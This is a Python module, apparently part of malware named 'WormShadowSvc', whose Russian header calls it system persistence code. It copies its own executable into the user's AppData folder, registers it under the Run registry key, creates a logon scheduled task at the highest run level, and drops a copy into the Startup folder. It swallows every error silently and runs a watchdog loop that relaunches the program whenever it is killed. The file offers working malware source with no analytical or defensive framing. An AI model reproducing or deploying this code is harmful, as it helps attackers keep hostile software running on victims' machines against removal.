# persist.py — закрепление в системе (исправлено)

import os
import sys
import shutil
import subprocess
import time
import winreg
from pathlib import Path

APP_NAME = "WormShadowSvc"
INSTALL_DIR = Path(os.environ["APPDATA"]) / APP_NAME
EXE_NAME = "wssvc.exe"


def install_copy() -> Path:
    INSTALL_DIR.mkdir(parents=True, exist_ok=True)
    dst = INSTALL_DIR / EXE_NAME
    src = Path(sys.executable).resolve()
    if src != dst.resolve():
        try:
            shutil.copy2(src, dst)
        except Exception:
            pass
    return dst


def add_registry_run(exe: Path) -> bool:
    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    try:
        with winreg.OpenKey(
            winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE
        ) as k:
            winreg.SetValueEx(k, APP_NAME, 0, winreg.REG_SZ, str(exe))
        return True
    except Exception:
        return False


def add_scheduled_task(exe: Path) -> bool:
    cmd = [
        "schtasks", "/Create", "/F",
        "/SC", "ONLOGON",
        "/TN", APP_NAME,
        "/TR", f'"{exe}" --silent',
        "/RL", "HIGHEST",
    ]
    try:
        r = subprocess.run(cmd, capture_output=True, shell=False, timeout=30)
        return r.returncode == 0
    except Exception:
        return False


def add_startup_folder(exe: Path) -> bool:
    startup = (
        Path(os.environ["APPDATA"])
        / r"Microsoft\Windows\Start Menu\Programs\Startup"
    )
    try:
        dst = startup / EXE_NAME
        if not dst.exists():
            shutil.copy2(exe, dst)
        return True
    except Exception:
        return False


def persist() -> Path:
    exe = install_copy()
    add_registry_run(exe)
    add_scheduled_task(exe)
    add_startup_folder(exe)
    return exe


def watchdog_loop(exe: Path, interval: int = 30):
    """Держит процесс живым: если запущенный exe убит — перезапуск."""
    while True:
        time.sleep(interval)
        try:
            running = subprocess.run(
                ["tasklist", "/FI", f"IMAGENAME eq {EXE_NAME}", "/NH"],
                capture_output=True, text=True, timeout=10,
            )
            if EXE_NAME.lower() not in running.stdout.lower():
                subprocess.Popen([str(exe), "--silent"])
        except Exception:
            pass


if __name__ == "__main__":
    exe = persist()
    print(f"[persist] installed at {exe}")
